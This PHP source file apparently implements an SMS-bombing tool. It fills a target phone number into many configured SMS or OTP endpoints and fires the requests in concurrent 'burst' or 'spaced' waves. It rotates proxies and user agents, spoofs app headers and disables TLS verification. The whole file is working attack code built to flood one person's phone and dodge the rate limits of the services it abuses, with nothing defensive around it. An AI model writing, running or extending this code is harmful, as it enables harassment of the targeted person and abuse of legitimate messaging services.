<?php
// dispatcher.php — curl_multi batch

declare(strict_types=1);

function dispatch_batch(array $requests): array {
    $mh = curl_multi_init();
    $handles = [];
    $results = [];

    foreach ($requests as $i => $req) {
        $ch = curl_init();
        $headers = array_merge([
            'Accept: application/json, text/plain, */*',
            'Accept-Language: id-ID,id;q=0.9,en;q=0.8',
            'X-Requested-With: com.app',
        ], $req['headers'] ?? []);

        curl_setopt_array($ch, [
            CURLOPT_URL               => $req['url'],
            CURLOPT_RETURNTRANSFER    => true,
            CURLOPT_TIMEOUT_MS        => $req['timeout'] ?? HTTP_TIMEOUT_MS,
            CURLOPT_CONNECTTIMEOUT_MS => HTTP_CONNECT_MS,
            CURLOPT_SSL_VERIFYPEER    => false,
            CURLOPT_SSL_VERIFYHOST    => 0,
            CURLOPT_FOLLOWLOCATION    => true,
            CURLOPT_MAXREDIRS         => 2,
            CURLOPT_USERAGENT         => $req['ua'] ?? cfg_pick_ua(cfg_ua_pool()),
            CURLOPT_HTTPHEADER        => $headers,
        ]);

        if (($req['method'] ?? 'POST') === 'POST') {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $req['body'] ?? '');
        }
        if (!empty($req['proxy'])) {
            curl_setopt($ch, CURLOPT_PROXY, $req['proxy']);
            curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
        }

        curl_multi_add_handle($mh, $ch);
        $handles[$i] = $ch;
    }

    do {
        $status = curl_multi_exec($mh, $active);
        if ($active) curl_multi_select($mh, 0.2);
    } while ($active && $status === CURLM_OK);

    foreach ($handles as $i => $ch) {
        $req   = $requests[$i];
        $errno = curl_errno($ch);
        $code  = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $resp  = (string)curl_multi_getcontent($ch);

        $ok  = $errno === 0 && $code >= 200 && $code < 300;
        $msg = '';
        if ($errno !== 0) {
            $msg = curl_error($ch);
        } else {
            $decoded = json_decode($resp, true);
            if (is_array($decoded)) {
                $msg = (string)($decoded['message'] ?? $decoded['msg'] ?? $decoded['error'] ?? substr($resp, 0, 120));
            } else {
                $msg = substr($resp, 0, 120);
            }
        }

        $results[] = [
            'ok'    => $ok,
            'name'  => (string)($req['name'] ?? 'request'),
            'event' => (string)($req['event'] ?? $req['name'] ?? 'send'),
            'code'  => $code ?: ($errno ?: 0),
            'msg'   => $msg,
        ];

        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);
    }

    curl_multi_close($mh);
    return $results;
}

function build_sms_requests(string $phone, int $count): array {
    $endpoints = cfg_sms_endpoints();
    $proxies   = cfg_proxies();
    $uas       = cfg_ua_pool();
    $reqs      = [];
    $n         = max(1, count($endpoints));

    for ($i = 0; $i < $count; $i++) {
        $ep = $endpoints[$i % $n];
        $reqs[] = [
            'name'    => $ep['name'],
            'event'   => 'sms_send',
            'url'     => $ep['url'],
            'method'  => $ep['method'] ?? 'POST',
            'body'    => str_replace('%s', $phone, (string)$ep['body']),
            'headers' => $ep['headers'] ?? ['Content-Type: application/json'],
            'ua'      => $uas[$i % count($uas)],
            'proxy'   => cfg_pick_proxy($proxies),
        ];
    }
    return $reqs;
}

function run_waves(array $requests, string $mode): array {
    if ($mode === 'burst')      $sleepUs = 0;
    elseif ($mode === 'spaced') $sleepUs = 200000;
    else                        $sleepUs = 50000;

    $all    = [];
    $chunks = array_chunk($requests, MAX_BATCH);
    foreach ($chunks as $idx => $chunk) {
        $all = array_merge($all, dispatch_batch($chunk));
        if ($sleepUs > 0 && $idx < count($chunks) - 1) usleep($sleepUs);
    }
    return $all;
}
